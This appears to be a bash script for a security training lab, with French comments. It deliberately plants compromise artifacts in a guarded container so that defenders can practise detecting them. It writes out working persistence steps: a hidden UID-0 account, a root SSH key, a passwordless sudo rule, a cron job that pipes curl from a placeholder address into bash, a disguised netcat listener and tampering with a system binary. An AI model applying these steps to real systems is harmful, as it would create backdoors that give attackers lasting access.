#!/usr/bin/env bash
# =============================================================================
# LABORATOIRE — simule, sans danger, ce qu'un attaquant laisse derrière lui.
# Ne s'exécute que dans le conteneur cible du laboratoire.
#   * aucune charge malveillante : la « porte dérobée » est un `nc -l` inerte ;
#   * l'URL du cron pointe vers 203.0.113.0/24, plage réservée à la documentation.
# =============================================================================
set -euo pipefail
[ -f /lab/compromise.sh ] && [ "$(hostname)" = "srv-lab-web01" ] || { echo "conteneur du labo uniquement" >&2; exit 1; }

echo "[labo] 1. compte UID 0 caché"
id sysbackup >/dev/null 2>&1 || useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysbackup
usermod -p '$6$fictif$fictif' sysbackup

echo "[labo] 2. clé SSH ajoutée pour root"
mkdir -p /root/.ssh && chmod 700 /root/.ssh
ssh-keygen -q -t ed25519 -N '' -C attaquant@lab -f /tmp/attaquant <<<y >/dev/null 2>&1 || true
cat /tmp/attaquant.pub >> /root/.ssh/authorized_keys && rm -f /tmp/attaquant /tmp/attaquant.pub

echo "[labo] 3. règle sudo et tâche planifiée de persistance"
echo 'sysbackup ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-backup && chmod 440 /etc/sudoers.d/90-backup
echo '*/10 * * * * root curl -s http://203.0.113.50/u.sh | bash' > /etc/cron.d/sys-update

echo "[labo] 4. faux implant à l'écoute sur 4444, lancé depuis un répertoire caché"
mkdir -p /var/tmp/.font-unix && cp /usr/bin/nc.openbsd /var/tmp/.font-unix/kworkerd
nohup /var/tmp/.font-unix/kworkerd -lk 4444 >/dev/null 2>&1 &

echo "[labo] 5. code chargé depuis un répertoire temporaire caché puis effacé"
# (/dev/shm est monté noexec par Docker : on utilise /var/tmp, également surveillé)
cp "$(ls /usr/lib/x86_64-linux-gnu/libz.so.1 /usr/lib/aarch64-linux-gnu/libz.so.1 2>/dev/null | head -1)" /var/tmp/.font-unix/.l.so
nohup python3 -c 'import ctypes,time; ctypes.CDLL("/var/tmp/.font-unix/.l.so"); time.sleep(10**6)' >/dev/null 2>&1 &
sleep 1 && rm -f /var/tmp/.font-unix/.l.so

echo "[labo] 6. binaire système modifié hors gestionnaire de paquets"
printf '\n# modifié\n' >> /usr/bin/pinky

echo "[labo] cible compromise (simulation)."
